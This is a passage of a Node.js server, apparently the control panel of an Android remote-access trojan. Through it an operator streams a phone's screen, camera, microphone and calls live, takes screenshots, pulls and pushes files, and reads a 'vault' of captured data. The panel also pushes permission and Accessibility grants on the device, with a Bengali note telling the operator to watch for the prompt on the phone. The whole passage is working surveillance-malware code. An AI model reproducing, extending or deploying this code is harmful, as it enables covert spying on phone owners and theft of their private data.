    el=document.createElement('audio');
    el.controls=true;el.autoplay=true;
  }else if(it.i){
    el=document.createElement('img');
  }else{
    body.innerHTML='<span class="dim">no inline preview</span>';
    return;
  }
  el.src=u;
  el.style.maxWidth='100%';
  el.style.maxHeight='100%';
  el.onerror=function(){body.innerHTML='<span class="dim">failed to load</span>'};
  body.appendChild(el);
}

function upload(list,pathEnc,done){
  var i=0;
  function next(){
    if(i>=list.length){toast('upload done');if(done)return done();return redraw();}
    var f=list[i++];
    toast('uploading '+f.name);
    fetch('/api/up?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(pathEnc)+
      '&name='+encodeURIComponent(f.name)+tq(),
      {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
      .catch(function(){toast('failed '+f.name)})
      .then(next);
  }
  next();
}

function txt(kind){
  closeAct();
  setTxt('phead','');
  var b=$('body');
  b.innerHTML='<div class="tools"><button class="btn" id="tr">⟳ Reload</button>'+
  '<button class="btn" id="tdl">⬇ Save</button></div><pre id="to" class="out">loading…</pre>';
  function load(){
    setTxt('to','loading…');
    cmd(kind,{},40000).then(function(r){
      setTxt('to',(r&&r.text)||(r&&r.err)||'empty');
    });
  }
  $('tr').onclick=load;
  $('tdl').onclick=function(){
    cmd(kind,{},40000).then(function(r){dlText(kind+'_'+Date.now()+'.txt',(r&&r.text)||'')});
  };
  load();
}

function vault(){
  closeAct();
  setTxt('phead','');
  var b=$('body');
  b.innerHTML='<div class="tools"><button class="btn" id="vl">⟳ Reload</button>'+
  '<button class="btn danger" id="vc">Clear</button>'+
  '<button class="btn" id="vdl">⬇ Save</button>'+
  '<input id="vf" placeholder="filter" style="max-width:150px"></div>'+
  '<div id="vo" class="vault"></div>';
  function load(){
    cmd('vault',{},40000).then(function(r){
      var box=$('vo');
      if(!box)return;
      box.innerHTML='';
      if(!r||!r.text||!r.text.trim()){
        box.innerHTML='<p class="dim">empty</p>';
        return;
      }
      r.text.split('=====================================').forEach(function(s){
        if(!s.trim())return;
        var c=document.createElement('div');
        c.className='vcard';
        c.textContent=s.trim();
        box.appendChild(c);
      });
    });
  }
  $('vl').onclick=load;
  $('vdl').onclick=function(){
    cmd('vault',{},40000).then(function(r){dlText('vault_'+Date.now()+'.txt',(r&&r.text)||'')});
  };
  $('vc').onclick=function(){
    if(!confirm('Clear all?'))return;
    cmd('vault_clear').then(function(){toast('cleared');load()});
  };
  $('vf').oninput=function(){
    var q=this.value.toLowerCase();
    var cs=document.querySelectorAll('.vcard');
    for(var i=0;i<cs.length;i++)cs[i].style.display=
      cs[i].textContent.toLowerCase().indexOf(q)>=0?'':'none';
  };
  load();
}

function perms(){
  closeAct();
  setTxt('phead','');
  var b=$('body');
  b.innerHTML='<div class="tools"><button class="btn" id="pr">⟳</button>'+
  '<button class="btn primary" id="pa">Grant all</button>'+
  '<button class="btn" id="pacc">♿ Accessibility</button></div>'+
  '<div id="pl" class="list"></div>';
  $('pr').onclick=perms;
  $('pa').onclick=function(){
    cmd('perm_wizard');toast('wizard opened');setTimeout(perms,2500);
  };
  $('pacc').onclick=function(){
    cmd('acc_request');toast('accessibility settings opened');setTimeout(perms,3000);
  };
  cmd('perm_list').then(function(r){
    var box=$('pl');
    if(!box)return;
    box.innerHTML='';
    (r&&r.items||[]).forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';ic.textContent=it.ok?'✅':'❌';
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.name;
      row.appendChild(ic);row.appendChild(nm);
      if(!it.ok){
        var btn=document.createElement('button');
        btn.className='btn';btn.textContent='Request';
        btn.onclick=function(e){
          e.stopPropagation();
          cmd('perm_request',{perm:it.perm});
          toast('sent — ফোনে ডায়ালগ দেখুন');
          setTimeout(perms,4000);
        };
        row.appendChild(btn);
      }
      box.appendChild(row);
    });
  });
}

function dlText(name,text){
  var blob=new Blob([text],{type:'text/plain'});
  var u=URL.createObjectURL(blob);
  var an=document.createElement('a');
  an.href=u;an.download=name;an.click();
  setTimeout(function(){URL.revokeObjectURL(u)},8000);
}

function shot(){
  toast('screenshot…');
  fetch('/api/shot'+('?'+tq().replace(/^&/,''))).then(function(r){
    if(!r.ok)throw 0;return r.blob();
  }).then(function(b){
    var u=URL.createObjectURL(b);
    showModal('<img src='+u+' style="max-width:100%;max-height:70vh;border-radius:10px">');
  }).catch(function(){toast('failed')});
}

function stopAll(){
  stopRec();
  if(streams.screen){cmd('screen_stop');streams.screen=false;}
  if(streams.cam){cmd('cam_stop');streams.cam=false;}
  if(streams.mic){cmd('mic_stop');streams.mic=false;}
  if(streams.snd){cmd('snd_stop');streams.snd=false;}
  if(streams.call){cmd('call_live_off');streams.call=false;}
  if(streams.voip){cmd('voip_stop');streams.voip=false;}
}

function rawCmd(c){
  try{if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:'cmd',device:cur,cmd:c}))}catch(e){}
}

function flushStops(){
  if(!cur||!ws||ws.readyState!==1)return;
  if(streams.screen)rawCmd('screen_stop');
  if(streams.cam)rawCmd('cam_stop');
  if(streams.mic)rawCmd('mic_stop');
  if(streams.snd)rawCmd('snd_stop');
  if(streams.call)rawCmd('call_live_off');
  if(streams.voip)rawCmd('voip_stop');
  streams.screen=streams.cam=streams.mic=streams.snd=streams.call=streams.voip=false;
}

function wire(){
  $('mok').onclick=function(){
    var v=$('mi').value.trim();
    var cb=askCb;
    closeModal();
    if(cb&&v)cb(v);
  };
  $('mno').onclick=closeModal;
  $('mi').onkeydown=function(e){
    if(e.key==='Enter')$('mok').click();
  };
  $('vclose').onclick=closeView;
  $('vdl').onclick=function(){if(curView)download(curView)};
  $('back').onclick=goBack;
  $('sclose').onclick=closeSheet;
  $('sheet').onclick=function(e){if(e.target.id==='sheet')closeSheet();};

  $('aBack1').onclick=function(){stopAll();closeAct();home()};
  $('aBack2').onclick=function(){stopAll();closeAct();home()};
  $('aBack3').onclick=function(){stopAll();closeAct();home()};

  $('pup').onclick=function(){if(pickUp)pickLoad(pickUp)};
  $('pmk').onclick=function(){
    ask('Folder name',function(v){
      cmd('file_mkdir',{path:pickEnc,name:v}).then(function(){pickLoad(pickEnc)});
    });
  };
  $('pok').onclick=function(){
    var cb=pickCb,c=pickPath;
    pickCb=null;
    $('picker').classList.remove('on');
    if(cb&&c)cb(c);
  };
  $('pclose').onclick=function(){
    pickCb=null;
    $('picker').classList.remove('on');
  };

  $('wallFile').onchange=function(e){
    var f=e.target.files[0];
    if(!f)return;
    toast('setting wallpaper…');
    fetch('/api/wall?id='+encodeURIComponent(cur)+'&dir='+encodeURIComponent(b64('/sdcard'))+tq(),
      {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
      .then(function(r){return r.json()})
      .then(function(d){toast(d&&d.ok?'wallpaper set':'failed')})
      .catch(function(){toast('failed')});
    e.target.value='';
  };

  window.addEventListener('pagehide',flushStops);
  window.addEventListener('beforeunload',flushStops);
  document.addEventListener('visibilitychange',function(){
    if(document.visibilityState==='visible'&&(!ws||ws.readyState>1))connect();
  });

  setInterval(function(){
    if(!cur||!ws||ws.readyState!==1)return;
    if(streams.screen)rawCmd('screen_ping');
    if(streams.cam)rawCmd('cam_ping');
    if(streams.mic)rawCmd('mic_ping');
    if(streams.snd)rawCmd('snd_ping');
  },3000);
}

wire();
window.__appReady=true;
connect();
})();`;

/* ==================== HELPERS ==================== */

function frame(type, tid, payload) {
  const b = Buffer.allocUnsafe(5 + payload.length);
  b[0] = type.charCodeAt(0);
  b.writeUInt32BE(tid >>> 0, 1);
  payload.copy(b, 5);
  return b;
}

function deviceList() {
  return [...devices.values()].map(d => ({
    id: d.id, info: d.info, online: d.online, lastSeen: d.lastSeen
  })).sort((a, b) => b.lastSeen - a.lastSeen);
}

function pushDevices() {
  const msg = JSON.stringify({ type: 'devices', list: deviceList() });
  for (const a of admins) if (alive(a)) a.send(msg);
}

function pushStatus(id, online) {
  const msg = JSON.stringify({ type: 'status', id, online });
  for (const a of admins) if (alive(a)) a.send(msg);
}

function json(res, code, obj) {
  try {
    if (res.writableEnded) return;
    res.writeHead(code, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
    res.end(JSON.stringify(obj));
  } catch (_) {}
}

/* upload with backpressure (buffer based) */
function pump(d, tid, buf, done) {
  let off = 0;
  const step = () => {
    if (!alive(d.ws)) return done(false);
    while (off < buf.length && d.ws.bufferedAmount < 4 * 1024 * 1024) {
      const end = Math.min(off + 32768, buf.length);
      d.ws.send(frame('U', tid, buf.subarray(off, end)));
      off = end;
    }
    if (off >= buf.length) return done(true);
    setTimeout(step, 12);
  };
  step();
}

/* upload with backpressure (streaming, no full buffer) */
function streamUp(d, tid, req, arm, done) {
  let pending = null;
  let ended = false;
  let finished = false;
  let scheduled = false;

  const finish = ok => {
    if (finished) return;
    finished = true;
    done(ok);
  };

  const flush = () => {
    if (finished) return;
    if (!alive(d.ws)) return finish(false);
    while (pending && pending.length) {
      if (d.ws.bufferedAmount > 4 * 1024 * 1024) {
        if (!scheduled) {
          scheduled = true;
          setTimeout(() => { scheduled = false; flush(); }, 12);
        }
        return;
      }
      const take = Math.min(32768, pending.length);
      const chunk = pending.subarray(0, take);
      pending = pending.length > take ? pending.subarray(take) : null;
      try { d.ws.send(frame('U', tid, chunk)); } catch (_) { return finish(false); }
    }
    if (ended) finish(true);
  };

  req.on('data', c => {
    arm();
    pending = pending ? Buffer.concat([pending, c]) : c;
    flush();
  });
  req.on('end', () => { ended = true; flush(); });
  req.on('aborted', () => finish(false));
  req.on('error', () => finish(false));
}

/* ==================== HTTP ==================== */

const server = http.createServer((req, res) => {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;

  if (path === '/healthz' || path === '/api/ping') {
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' });
    return res.end('ok');
  }

  if (path === '/') {
    if (!tokenOk(url)) {
      res.writeHead(401, { 'Content-Type': 'text/plain' });
      return res.end('401 — add ?t=<TOKEN>');
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    return res.end(PAGE.replace('<!--APPJS-->', () => APPJS));
  }

  if (path === '/app.js') {
    res.writeHead(200, {
      'Content-Type': 'application/javascript; charset=utf-8',
      'Cache-Control': 'no-store'
    });
    return res.end(APPJS);
  }

  if (!tokenOk(url)) return json(res, 401, { err: 'auth' });

  if (path === '/api/devices') return json(res, 200, { list: deviceList() });

  if (path === '/api/dl') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    const cid = nextCid();
    const name = safeName(url.searchParams.get('name') || 'file.bin');
    const inline = url.searchParams.get('inline') === '1';
    const mime = mimeOf(name);
    const rng = parseRange(req.headers.range);

    const t = {
      res, kind: 'dl', name, mime, inline, rng, started: false,
      timer: null, deviceId: d.id, tid
    };
    transfers.set(tid, t);
    t.timer = setTimeout(() => {
      if (t.started) return;
      transfers.delete(tid);
      try { json(res, 504, { err: 'device timeout' }); } catch (_) {}
    }, 20000);

    res.on('close', () => {
      if (!transfers.has(tid)) return;
      transfers.delete(tid);
      clearTimeout(t.timer);
      if (alive(d.ws)) {
        try { d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'file_abort', tid })); } catch (_) {}
      }
    });

    d.ws.send(JSON.stringify({
      type: 'cmd', id: cid, cmd: 'file_get', tid,
      path: url.searchParams.get('path'),
      offset: rng ? rng.start : 0,
      len: rng ? rng.len : -1
    }));
    return;
  }

  if ((path === '/api/up' || path === '/api/wall') && req.method === 'POST') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    const cid = nextCid();
    const isWall = path === '/api/wall';
    const name = isWall ? 'wall_in_' + Date.now() + '.jpg'
      : safeName(url.searchParams.get('name'));
    const dir = isWall ? url.searchParams.get('dir') : url.searchParams.get('path');

    const t = { res, kind: isWall ? 'wall' : 'up', deviceId: d.id, timer: null, tid };
    transfers.set(tid, t);
    req.pause();

    const arm = () => {
      clearTimeout(t.timer);
      t.timer = setTimeout(() => {
        if (!transfers.has(tid)) return;
        transfers.delete(tid);
        upWait.delete(cid);
        try { json(res, 504, { err: 'upload timeout' }); } catch (_) {}
      }, 30000);
    };
    arm();

    const go = ok => {
      if (!ok) {
        clearTimeout(t.timer);
        if (transfers.has(tid)) {
          transfers.delete(tid);
          try { json(res, 500, { err: 'device refused' }); } catch (_) {}
        }
        return;
      }
      req.resume();
      streamUp(d, tid, req, arm, ok2 => {
        clearTimeout(t.timer);
        if (!ok2) {
          const x = transfers.get(tid);
          if (x) {
            transfers.delete(tid);
            try { json(res, 410, { err: 'gone' }); } catch (_) {}
          }
          return;
        }
        if (alive(d.ws)) {
          try {
            d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_put_end', tid }));
          } catch (_) {
            const x = transfers.get(tid);
            if (x) { transfers.delete(tid); try { json(res, 410, { err: 'gone' }); } catch (_) {} }
          }
        }
      });
    };

    upWait.set(cid, { tid, go, at: Date.now() });

    try {
      d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_put', tid, path: dir, name }));
    } catch (_) {
      upWait.delete(cid);
      transfers.delete(tid);
      clearTimeout(t.timer);
      return json(res, 410, { err: 'gone' });
    }

    setTimeout(() => {
      const w = upWait.get(cid);
      if (!w) return;
      upWait.delete(cid);
      if (!transfers.has(tid)) return;
      go(true);
    }, UP_ACK_MS);

    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('404');
});

/* ==================== WEBSOCKET ==================== */

const wss = new WebSocketServer({
  server,
  path: '/ws',
  maxPayload: 32 * 1024 * 1024,
  perMessageDeflate: false,
  clientTracking: true
});

wss.on('connection', (ws, req) => {
  try {
    const u = new URL(req.url, 'http://x');
    if (!tokenOk(u)) { ws.close(4001, 'auth'); return; }
  } catch (_) {}

  ws.role = null;
  ws.sub = null;
  ws.alive = true;
  ws.on('pong', () => { ws.alive = true; });

  ws.on('message', (data, isBinary) => {
    if (isBinary) return onBinary(ws, data);

    let m;
    try { m = JSON.parse(data.toString()); } catch (_) { return; }

    if (m.type === 'hello') return onHello(ws, m);
    if (m.type === 'ping') { if (alive(ws)) ws.send('{"type":"pong"}'); return; }
    if (m.type === 'sub') { ws.sub = m.id; return; }
    if (m.type === 'cmd') return onCmd(ws, m);
    if (m.type === 'res' || m.type === 'loc' || m.type === 'call') return onRes(ws, m);
    if (m.type === 'file_meta' || m.type === 'file_err' ||
        m.type === 'file_end' || m.type === 'file_put_done') return onFile(m);
  });

  ws.on('close', () => {
    admins.delete(ws);
    stopOrphanStreams(ws);

    if (ws.role !== 'device' || !ws.deviceId) return;

    const d = devices.get(ws.deviceId);
    const wasThis = d && d.ws === ws;
    if (wasThis) {
      d.online = false;
      d.ws = null;
      d.lastSeen = Date.now();
      pushDevices();
      pushStatus(d.id, false);
    }

    for (const [tid, t] of transfers) {
      if (t.deviceId !== ws.deviceId) continue;
      if (t.kind === 'dl') {
        if (t.started) {
          try { t.res.end(); } catch (_) {}
        } else {
          try { json(t.res, 504, { err: 'device gone' }); } catch (_) {}
        }
      } else {
        try { json(t.res, 410, { err: 'gone' }); } catch (_) {}
      }
      clearTimeout(t.timer);
      transfers.delete(tid);
    }
  });

  ws.on('error', () => {});
});

function onHello(ws, m) {
  if (m.role === 'device') {
    const id = String(m.id || '').slice(0, 64) || crypto.randomBytes(8).toString('hex');
    const old = devices.get(id);
    if (old && old.ws && old.ws !== ws) { try { old.ws.close(); } catch (_) {} }

    ws.role = 'device';
    ws.deviceId = id;
    devices.set(id, { id, info: m.info || {}, ws, online: true, lastSeen: Date.now() });
    if (alive(ws)) ws.send(JSON.stringify({ type: 'welcome', id }));
    pushDevices();
    pushStatus(id, true);
    return;
  }

  if (m.role === 'admin') {
    ws.role = 'admin';
    admins.add(ws);
    if (alive(ws)) ws.send(JSON.stringify({ type: 'devices', list: deviceList() }));
  }
}

function onCmd(ws, m) {
  if (ws.role !== 'admin') return;
  const d = devices.get(m.device);
  if (!d || !d.online || !alive(d.ws)) {
    if (alive(ws)) ws.send(JSON.stringify({ type: 'res', id: m.id, ok: false, err: 'offline' }));
    return;
  }
  ws.sub = m.device;
  if (START_KIND[m.cmd]) addStream(ws, m.device, START_KIND[m.cmd]);
  if (STOP_KIND[m.cmd]) delStream(ws, m.device, STOP_KIND[m.cmd]);
  d.ws.send(JSON.stringify({ type: 'cmd', id: m.id, cmd: m.cmd, ...(m.args || {}) }));
}

function onRes(ws, m) {
  if (ws.role !== 'device') return;

  if (m.type === 'res' && m.id) {
    const w = upWait.get(m.id);
    if (w) {
      upWait.delete(m.id);
      w.go(m.ok !== false);
    }
  }

  const s = JSON.stringify(m);
  for (const a of admins) if (a.sub === ws.deviceId && alive(a)) a.send(s);
}

function onBinary(ws, data) {
  if (ws.role === 'device') {
    if (data.length < 5) return;
    const type = String.fromCharCode(data[0]);
    const tid = data.readUInt32BE(1);
    if (type === 'F') {
      const t = transfers.get(tid);
      if (t && t.kind === 'dl') {
        try { t.res.write(data.subarray(5)); } catch (_) {}
      }
      return;
    }
    for (const a of admins) if (a.sub === ws.deviceId && alive(a)) a.send(data);
    return;
  }
  if (ws.role === 'admin') {
    const d = devices.get(ws.sub);
    if (d && alive(d.ws)) d.ws.send(data);
  }
}

function onFile(m) {
  const t = transfers.get(m.tid);
  if (!t) return;

  if (m.type === 'file_meta') {
    if (t.started || t.res.writableEnded) { transfers.delete(m.tid); return; }
    t.started = true;
    clearTimeout(t.timer);

    const total = Number(m.size || 0);
    const start = Number(m.start || 0);
    const len = Number(m.len || 0);

    let code = 200;
    let from = 0;
    let to = total - 1;

    if (t.rng) {
      from = Math.min(start, Math.max(0, total - 1));
      to = len > 0 ? Math.min(total - 1, from + len - 1) : total - 1;
      code = 206;
    }

    const headers = {
      'Content-Type': t.mime,
      'Cache-Control': 'no-store',
      'Accept-Ranges': 'bytes',
      'Content-Disposition': (t.inline ? 'inline' : 'attachment') + '; filename="' + t.name + '"'
    };
    if (code === 206) {
      headers['Content-Range'] = 'bytes ' + from + '-' + to + '/' + total;
      headers['Content-Length'] = String(Math.max(0, to - from + 1));
    } else if (total > 0) {
      headers['Content-Length'] = String(total);
    }

    try { t.res.writeHead(code, headers); } catch (_) {}
    return;
  }

  if (m.type === 'file_err') {
    clearTimeout(t.timer);
    transfers.delete(m.tid);
    try {
      if (t.started) t.res.end();
      else { t.res.statusCode = 404; t.res.end('not found'); }
    } catch (_) {}
    return;
  }

  if (m.type === 'file_end') {
    transfers.delete(m.tid);
    try { t.res.end(); } catch (_) {}
    return;
  }

  if (m.type === 'file_put_done') {
    transfers.delete(m.tid);
    if (t.kind === 'wall' && m.ok && m.path) {
      const d = devices.get(t.deviceId);
      if (d && alive(d.ws)) {
        d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'wallpaper_set', path: m.path }));
      }
      try { json(t.res, 200, { ok: true }); } catch (_) {}
      return;
    }
    try { json(t.res, 200, { ok: !!m.ok }); } catch (_) {}
  }
}

setInterval(() => {
  const now = Date.now();
  for (const [id, d] of devices) {
    if (!d.online && now - d.lastSeen > OFFLINE_TTL) devices.delete(id);
  }
  for (const [cid, w] of upWait) {
    if (now - w.at > 60000) upWait.delete(cid);
  }
  for (const ws of wss.clients) {
    if (ws.alive === false) { try { ws.terminate(); } catch (_) {} continue; }
    ws.alive = false;
    try { ws.ping(); } catch (_) {}
  }
}, 30000);

server.listen(PORT, () => console.log('phcpw on ' + PORT + (AUTH ? ' (token)' : ' (open)')));